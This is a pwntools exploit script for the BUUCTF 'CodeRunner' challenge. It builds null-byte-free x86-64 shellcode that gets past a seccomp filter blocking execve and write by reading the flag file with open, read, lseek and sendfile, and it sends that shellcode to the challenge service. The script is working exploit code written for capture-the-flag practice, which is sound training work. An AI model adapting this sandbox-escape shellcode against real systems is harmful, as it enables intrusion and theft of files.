#!/usr/bin/env python3
# CodeRunner (BUUCTF) — shellcode sandbox exploit
#
# 漏洞类型: 任意代码执行 (shellcode runner)
#   main() -> seccomp(ALLOW, KILL execve=0x3b, KILL write=0x1)
#          -> mmap(NULL, 0x400, RWX, PRIVATE|ANON)   (返回 RWX 页)
#          -> read(0, buf, 0x80)                     (最多 128 字节 shellcode)
#          -> 逐字节检查: 含 0x00 则 exit(0)          (shellcode 必须无空字节)
#          -> call buf
#
# 解法: 无空字节 ORW shellcode
#   open("/flag") -> read -> lseek(0) -> sendfile(1, fd, 0, 0x80)
#   write 被 seccomp 杀掉, 改用 sendfile 泄 flag;
#   read 把 fd 偏移推到 EOF, 故 sendfile 前需 lseek 回 0;
#   若 /flag 打开失败, fallback 到相对路径 "flag"。
import sys
from pwn import *

context(arch='amd64', os='linux', log_level='info')

host = "127.0.0.1"   # TODO: 填远程 host
port = 9997          # TODO: 填远程 port


def build_sc(path="/flag"):
    """Build null-byte-free ORW shellcode for a 5-char absolute path (/xxxx),
    falling back to open("flag") if the primary open fails."""
    assert len(path) == 5 and path[0] == '/'
    tail = int.from_bytes(path[1:].encode(), 'little')  # e.g. "flag" -> 0x67616c66
    sc = b""
    # build "<path>" on stack
    sc += b"\x48\x31\xc0"                              # xor rax, rax
    sc += b"\x50"                                      # push rax (null terminator)
    sc += b"\x48\xc7\xc0" + p32(tail & 0xffffffff)     # mov rax, imm32 (tail)
    sc += b"\x48\xc1\xe0\x08"                          # shl rax, 8
    sc += b"\x48\x83\xc0\x2f"                          # add rax, 0x2f ('/')
    sc += b"\x50"                                      # push rax
    sc += b"\x48\x89\xe7"                              # mov rdi, rsp
    # open(path, 0, 0)
    sc += b"\x31\xf6"                                  # xor esi, esi (O_RDONLY)
    sc += b"\x31\xd2"                                  # xor edx, edx (mode)
    sc += b"\x48\x31\xc0"                              # xor rax, rax
    sc += b"\xb0\x02"                                  # mov al, 2 (SYS_open)
    sc += b"\x0f\x05"                                  # syscall
    sc += b"\x48\x89\xc7"                              # mov rdi, rax (fd)
    sc += b"\x48\x85\xc0"                              # test rax, rax
    sc += b"\x79\x17"                                  # jns +0x17 (skip fallback)
    # fallback: open("flag")
    sc += b"\x48\x31\xc0"                              # xor rax, rax
    sc += b"\x50"                                      # push rax
    sc += b"\x68\x66\x6c\x61\x67"                      # push 0x67616c66 ("flag")
    sc += b"\x48\x89\xe7"                              # mov rdi, rsp
    sc += b"\x31\xf6"                                  # xor esi, esi
    sc += b"\x31\xd2"                                  # xor edx, edx
    sc += b"\xb0\x02"                                  # mov al, 2
    sc += b"\x0f\x05"                                  # syscall
    sc += b"\x48\x89\xc7"                              # mov rdi, rax
    # read(fd, rsp, 0x80)
    sc += b"\x48\x89\xe6"                              # mov rsi, rsp
    sc += b"\x48\x31\xc0"                              # xor rax, rax
    sc += b"\x31\xd2"                                  # xor edx, edx
    sc += b"\xb2\x80"                                  # mov dl, 0x80
    sc += b"\x0f\x05"                                  # syscall (SYS_read)
    # lseek(fd, 0, SEEK_SET)
    sc += b"\x31\xf6"                                  # xor esi, esi
    sc += b"\x31\xd2"                                  # xor edx, edx
    sc += b"\xb0\x08"                                  # mov al, 8 (SYS_lseek)
    sc += b"\x0f\x05"                                  # syscall
    # sendfile(1, fd, NULL, 0x80)
    sc += b"\x48\x89\xfe"                              # mov rsi, rdi (in_fd)
    sc += b"\x6a\x01"                                  # push 1
    sc += b"\x5f"                                      # pop rdi (out_fd = stdout)
    sc += b"\x31\xd2"                                  # xor edx, edx (offset NULL)
    sc += b"\x45\x31\xd2"                              # xor r10d, r10d
    sc += b"\x41\xb2\x80"                              # mov r10b, 0x80 (count)
    sc += b"\xb0\x28"                                  # mov al, 40 (SYS_sendfile)
    sc += b"\x0f\x05"                                  # syscall
    # exit(0)
    sc += b"\x31\xff"                                  # xor edi, edi
    sc += b"\xb0\x3c"                                  # mov al, 60 (SYS_exit)
    sc += b"\x0f\x05"                                  # syscall

    assert b"\x00" not in sc, "shellcode contains null byte"
    assert len(sc) <= 0x80, f"shellcode too long: {len(sc)}"
    return sc


def main():
    sc = build_sc("/flag")
    log.info(f"shellcode length = {len(sc)}")

    if '--local' in sys.argv:
        io = process('./CodeRunner')
    else:
        io = remote(host, port, ssl=True, sni=host)

    io.recvuntil(b'Your code >')
    io.send(sc)
    data = io.recvall(timeout=5)
    print(data.decode('latin-1', errors='replace'))


if __name__ == '__main__':
    main()
